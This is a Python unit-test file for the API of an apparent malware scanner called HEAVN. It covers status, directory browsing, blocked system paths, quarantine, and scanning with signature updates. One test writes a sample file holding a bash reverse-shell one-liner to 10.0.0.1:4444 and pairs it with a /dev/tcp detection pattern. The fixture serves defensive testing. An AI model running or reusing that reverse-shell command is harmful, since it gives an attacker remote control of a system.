from __future__ import annotations

import json
import os
import tempfile
import unittest
from typing import final
from urllib.parse import parse_qs, urlparse

from internal.api.response import ErrCodeInvalidPath
from internal.api.server import DBStatus, NewServer, Request, SandboxStatus


@final
class stubStatusStore:
    def __init__(self, status: DBStatus | None = None, err: Exception | None = None) -> None:
        self._status: DBStatus = status or DBStatus()
        self._err: Exception | None = err

    def GetDBStatus(self, ctx: object = None) -> DBStatus:
        _ = ctx
        if self._err is not None:
            raise self._err
        return self._status


@final
class ResponseRecorder:
    def __init__(self) -> None:
        self.Code: int = 200
        self.Headers: dict[str, str] = {}
        self.Body: bytearray = bytearray()

    def SetHeader(self, key: str, value: str) -> None:
        self.Headers[key] = value

    def WriteHeader(self, status: int) -> None:
        self.Code = status

    def Write(self, data: bytes) -> None:
        self.Body.extend(data)


def newTestRequest(method: str, raw_url: str) -> Request:
    parsed = urlparse(raw_url)
    return Request(
        method=method,
        path=parsed.path,
        query=parse_qs(parsed.query, keep_blank_values=True),
        context=None,
    )


def _decodeJSONObject(data: bytearray) -> dict[str, object]:
    # json.loads returns Any in typeshed
    loaded: object = json.loads(data.decode("utf-8"))  # pyright: ignore[reportAny]
    assert isinstance(loaded, dict)
    result: dict[str, object] = {}
    for k, v in loaded.items():  # pyright: ignore[reportUnknownVariableType]
        assert isinstance(k, str)
        result[k] = v
    return result


class TestAPI(unittest.TestCase):
    def test_handle_status(self) -> None:
        srv = NewServer(
            stubStatusStore(
                status=DBStatus(
                    DBVersion="2026.12.12-1",
                    LastUpdatedAt="2026-12-12T04:00:00Z",
                    SignatureCount=148,
                )
            ),
            SandboxStatus(
                Available=True,
                Runtime="podman",
                Image="heavn-sandbox:alpine",
                ImageReady=True,
            ),
        )

        rec = ResponseRecorder()
        srv.ServeHTTP(rec, newTestRequest("GET", "/api/v1/status"))

        self.assertEqual(rec.Code, 200)
        self.assertEqual(rec.Headers.get("Content-Type"), "application/json; charset=utf-8")

        body = _decodeJSONObject(rec.Body)
        self.assertEqual(body["appName"], "HEAVN")
        self.assertEqual(body["dbVersion"], "2026.12.12-1")
        self.assertEqual(body["signatureCount"], 148)
        self.assertIn("activeScanId", body)
        self.assertIsNone(body["activeScanId"])

        sbx = body["sandbox"]
        assert isinstance(sbx, dict)
        self.assertEqual(sbx["runtime"], "podman")
        self.assertTrue(sbx["available"])
        self.assertEqual(sbx["image"], "heavn-sandbox:alpine")
        self.assertTrue(sbx["imageReady"])

    def test_handle_browse_subdirs_only_and_empty(self) -> None:
        with tempfile.TemporaryDirectory() as root:
            for d in ("Projects", "Downloads"):
                os.mkdir(os.path.join(root, d), 0o755)
            with open(os.path.join(root, "notes.txt"), "w", encoding="utf-8") as f:
                _ = f.write("hello")

            srv = NewServer(stubStatusStore(), SandboxStatus(Runtime="none"))

            rec = ResponseRecorder()
            srv.ServeHTTP(rec, newTestRequest("GET", f"/api/v1/fs/browse?path={root}"))
            self.assertEqual(rec.Code, 200, rec.Body.decode("utf-8"))

            resp = _decodeJSONObject(rec.Body)
            self.assertEqual(resp["currentPath"], root)
            self.assertEqual(resp["parentPath"], os.path.dirname(root))
            raw_entries = resp["entries"]
            assert isinstance(raw_entries, list)
            entries: list[object] = list(raw_entries)  # pyright: ignore[reportUnknownArgumentType]
            self.assertEqual(len(entries), 2)
            first = entries[0]
            second = entries[1]
            assert isinstance(first, dict) and isinstance(second, dict)
            self.assertEqual(first["name"], "Downloads")
            self.assertEqual(second["name"], "Projects")
            self.assertTrue(first["isDir"])

            empty_dir = os.path.join(root, "Downloads")
            rec_empty = ResponseRecorder()
            srv.ServeHTTP(rec_empty, newTestRequest("GET", f"/api/v1/fs/browse?path={empty_dir}"))
            self.assertEqual(rec_empty.Code, 200)

            raw_map = _decodeJSONObject(rec_empty.Body)
            self.assertEqual(raw_map["entries"], [])

    def test_handle_browse_forbidden_and_missing_paths(self) -> None:
        srv = NewServer(stubStatusStore(), SandboxStatus(Runtime="none"))

        for forbidden in ("/proc", "/proc/1", "/sys", "/dev", "/dev/shm"):
            rec = ResponseRecorder()
            srv.ServeHTTP(rec, newTestRequest("GET", f"/api/v1/fs/browse?path={forbidden}"))
            self.assertEqual(rec.Code, 400, f"path {forbidden!r} status = {rec.Code}")

            err_resp = _decodeJSONObject(rec.Body)
            err_obj = err_resp["error"]
            assert isinstance(err_obj, dict)
            self.assertEqual(err_obj["code"], ErrCodeInvalidPath)

        with tempfile.TemporaryDirectory() as tmp_dir:
            missing = os.path.join(tmp_dir, "does-not-exist")
            rec_missing = ResponseRecorder()
            srv.ServeHTTP(rec_missing, newTestRequest("GET", f"/api/v1/fs/browse?path={missing}"))
            self.assertEqual(rec_missing.Code, 404)

            err_resp = _decodeJSONObject(rec_missing.Body)
            err_obj = err_resp["error"]
            assert isinstance(err_obj, dict)
            self.assertEqual(err_obj["code"], ErrCodeInvalidPath)

    def test_serve_static_web_and_block_traversal(self) -> None:
        with tempfile.TemporaryDirectory() as tmp_dir:
            index_file = os.path.join(tmp_dir, "index.html")
            with open(index_file, "w", encoding="utf-8") as fh:
                fh.write("<!doctype html><html><body>HEAVN</body></html>")

            srv = NewServer(stubStatusStore(), SandboxStatus(), web_dir=tmp_dir)

            rec_root = ResponseRecorder()
            srv.ServeHTTP(rec_root, newTestRequest("GET", "/"))
            self.assertEqual(rec_root.Code, 200)
            self.assertEqual(rec_root.Headers.get("Content-Type"), "text/html; charset=utf-8")
            self.assertIn(b"HEAVN", rec_root.Body)

            rec_trav = ResponseRecorder()
            srv.ServeHTTP(rec_trav, newTestRequest("GET", "/../etc/passwd"))
            self.assertEqual(rec_trav.Code, 404)

    def test_scan_sse_cancel_and_db_update(self) -> None:
        from cmd.heavn.main import dbStatusAdapter
        from internal.db import db as db_mod

        with tempfile.TemporaryDirectory() as tmp_dir:
            store = db_mod.Open(os.path.join(tmp_dir, "heavn.db"))
            try:
                manifest_file = os.path.join(tmp_dir, "manifest.json")
                with open(manifest_file, "w", encoding="utf-8") as fh:
                    json.dump(
                        {
                            "version": "2026.12.28-1",
                            "publishedAt": "2026-12-28T09:00:00Z",
                            "signatures": [
                                {
                                    "id": "SIG-PAT-1",
                                    "name": "Test.RevShell",
                                    "type": "pattern",
                                    "value": r"/dev/tcp/[0-9.]+/[0-9]+",
                                    "severity": "high",
                                    "active": True,
                                }
                            ],
                        },
                        fh,
                    )

                scan_dir = os.path.join(tmp_dir, "samples")
                os.mkdir(scan_dir)
                with open(os.path.join(scan_dir, "bad.sh"), "w", encoding="utf-8") as fh:
                    fh.write("bash -i >& /dev/tcp/10.0.0.1/4444 0>&1\n")

                srv = NewServer(dbStatusAdapter(store), SandboxStatus(), manifest_path=manifest_file)

                rec_upd = ResponseRecorder()
                req_upd = newTestRequest("POST", "/api/v1/db/update")
                srv.ServeHTTP(rec_upd, req_upd)
                self.assertEqual(rec_upd.Code, 200)
                upd_body = _decodeJSONObject(rec_upd.Body)
                self.assertEqual(upd_body["currentVersion"], "2026.12.28-1")
                self.assertEqual(upd_body["totalSignatures"], 1)

                rec_scan = ResponseRecorder()
                req_scan = newTestRequest("POST", "/api/v1/scan")
                req_scan.body = json.dumps({"targetPath": scan_dir}).encode("utf-8")
                srv.ServeHTTP(rec_scan, req_scan)
                self.assertEqual(rec_scan.Code, 202)
                scan_id = str(_decodeJSONObject(rec_scan.Body)["scanId"])

                rec_stream = ResponseRecorder()
                srv.ServeHTTP(rec_stream, newTestRequest("GET", f"/api/v1/scan/{scan_id}/stream"))
                self.assertEqual(rec_stream.Code, 200)
                self.assertIn("text/event-stream", rec_stream.Headers.get("Content-Type", ""))
                stream_text = rec_stream.Body.decode("utf-8")
                self.assertIn("event: progress", stream_text)
                self.assertIn("event: completed", stream_text)
                self.assertIn("Test.RevShell", stream_text)

                rec_cancel = ResponseRecorder()
                srv.ServeHTTP(rec_cancel, newTestRequest("POST", f"/api/v1/scan/{scan_id}/cancel"))
                self.assertEqual(rec_cancel.Code, 200)
            finally:
                store.Close()

    def test_quarantine_and_sandbox_unavailable(self) -> None:
        from cmd.heavn.main import dbStatusAdapter
        from internal.db import db as db_mod

        with tempfile.TemporaryDirectory() as tmp_dir:
            store = db_mod.Open(os.path.join(tmp_dir, "heavn.db"))
            try:
                sample = os.path.join(tmp_dir, "dropper.sh")
                with open(sample, "w", encoding="utf-8") as fh:
                    fh.write("#!/bin/sh\necho test\n")

                srv = NewServer(
                    dbStatusAdapter(store),
                    SandboxStatus(Available=False, Runtime="none", ImageReady=False),
                    vault_dir=os.path.join(tmp_dir, "vault"),
                )

                # Sandbox returns 503 when runtime unavailable
                rec_sbx = ResponseRecorder()
                req_sbx = newTestRequest("POST", "/api/v1/sandbox/analyze")
                req_sbx.body = json.dumps({"filePath": sample}).encode("utf-8")
                srv.ServeHTTP(rec_sbx, req_sbx)
                self.assertEqual(rec_sbx.Code, 503)

                # Quarantine -> list -> restore -> delete
                rec_q = ResponseRecorder()
                req_q = newTestRequest("POST", "/api/v1/quarantine")
                req_q.body = json.dumps(
                    {"filePath": sample, "threatName": "Test.Dropper", "detectionMethod": "heuristic"}
                ).encode("utf-8")
                srv.ServeHTTP(rec_q, req_q)
                self.assertEqual(rec_q.Code, 201)
                qid = str(_decodeJSONObject(rec_q.Body)["id"])
                self.assertFalse(os.path.exists(sample))

                rec_list = ResponseRecorder()
                srv.ServeHTTP(rec_list, newTestRequest("GET", "/api/v1/quarantine"))
                self.assertEqual(rec_list.Code, 200)
                items = _decodeJSONObject(rec_list.Body)["items"]
                assert isinstance(items, list)
                self.assertEqual(len(items), 1)

                rec_res = ResponseRecorder()
                srv.ServeHTTP(rec_res, newTestRequest("POST", f"/api/v1/quarantine/{qid}/restore"))
                self.assertEqual(rec_res.Code, 200)
                self.assertTrue(os.path.exists(sample))
            finally:
                store.Close()


if __name__ == "__main__":
    _ = unittest.main()
